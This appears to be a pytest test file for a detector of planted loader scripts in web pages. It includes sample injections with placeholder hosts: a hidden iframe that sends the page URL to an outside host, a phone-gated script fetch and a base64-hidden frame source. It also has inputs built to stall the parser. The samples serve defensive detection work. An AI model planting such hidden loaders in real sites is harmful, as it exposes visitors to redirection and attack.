"""Planted loaders by what they do (threats/loader_signs.py). The samples keep the form of real ones, not their names."""
import time

import pytest

from threats.loader_signs import shape, signs

HIDDEN_FRAME = """<script>(function(){var d=document;if(d.getElementById("__x"))return;var f=d.createElement("iframe");f.id="__x";
f.src="https://HOST/channel/A.B.CD/p/p.html?ref="+encodeURIComponent(location.href);
f.style.cssText="position:fixed;top:0;left:-1000px;width:1px;height:1px;opacity:0;pointer-events:none";d.body.appendChild(f)})()</script>"""


def found(html, page="site.com.tr"):
    return [(f["host"], f["signs"]) for f in signs(html.encode(), page)]


def test_a_frame_nobody_is_meant_to_see():
    assert found(HIDDEN_FRAME.replace("HOST", "kit.example")) == [("kit.example", ["frame", "hidden"])]
    assert found('<iframe src="//kit.example/x" style="display:none"></iframe>') == [("kit.example", ["frame", "hidden"])]
    assert found('<iframe src="https://kit.example/x" width=1 height="1"></iframe>') == [("kit.example", ["frame", "hidden"])]
    # a frame people see, the site's own hidden frame, the tag manager's
    assert found('<iframe src="https://video.example/x" width="560" height="315"></iframe>') == []
    assert found('<iframe src="https://static.site.com.tr/x" style="display:none"></iframe>', "www.site.com.tr") == []
    assert found('<iframe src="https://www.googletagmanager.com/ns.html" height="0" width="0"></iframe>') == []


def test_a_script_that_waits_for_a_phone_or_hides_its_address():
    gate = '<script>if(/iPhone|iPad/.test(navigator.userAgent)){var s=new Image();s.src="https://kit.example/a.js"}</script>'
    assert found(gate) == [("kit.example", ["gate"])]
    coded = '<script>var f=d.createElement("iframe");f.style.opacity="0";f.src=atob("aHR0cHM6Ly9raXQuZXhhbXBsZS8=")</script>'
    assert found(coded) == [(None, ["frame", "hidden", "decode"])]
    assert found('<script>var a="https://kit.example/x"</script>') == []


def test_a_script_from_a_free_hosting_name():
    assert found('<script src="https://abcd.pages.dev/boot.js" data-code="1"></script>') == [("abcd.pages.dev", ["free"])]
    assert found('<script src="https://cdn.example/boot.js"></script>') == []


def test_the_same_loader_has_the_same_shape():
    a, b = (signs(HIDDEN_FRAME.replace("HOST", h).replace("A.B.CD", c).encode(), "site.com.tr")[0]["shape"]
            for h, c in (("kit.example", "Z.Z.ZZ"), ("other.example", "Q.Q.QQ")))
    assert a == b != shape(b"var x = 1")


def test_settings_and_data_are_not_loaders():
    many = "".join(f'"https://h{i}.example/",' for i in range(9))
    assert found(f"<script>var ua=/iPhone/,l=[{many}]</script>") == []
    assert found('<script type="application/ld+json">{"os":"iPhone","u":"https://kit.example/"}</script>') == []


@pytest.mark.parametrize("page", [b"<script>" * 250_000, b"<script>" + b"\"" * 190_000, b"<iframe src=" * 170_000,
                                  b"<script>" + b"//a.b" * 39_000, b"<script>" + b"/*" * 95_000 + b"iPhone//x.example/</script>",
                                  b"<script>iPhone//x.example/ \"" + b"a" * 190_000, b"<script>opacity:" + b" " * 190_000,
                                  (b"<script>iPhone//x.example/" + b"'`\"" * 60_000 + b"</script>") * 10])
def test_a_page_written_to_keep_us_busy_does_not(page):
    began = time.perf_counter()
    signs(page, "site.com.tr")
    assert time.perf_counter() - began < 5
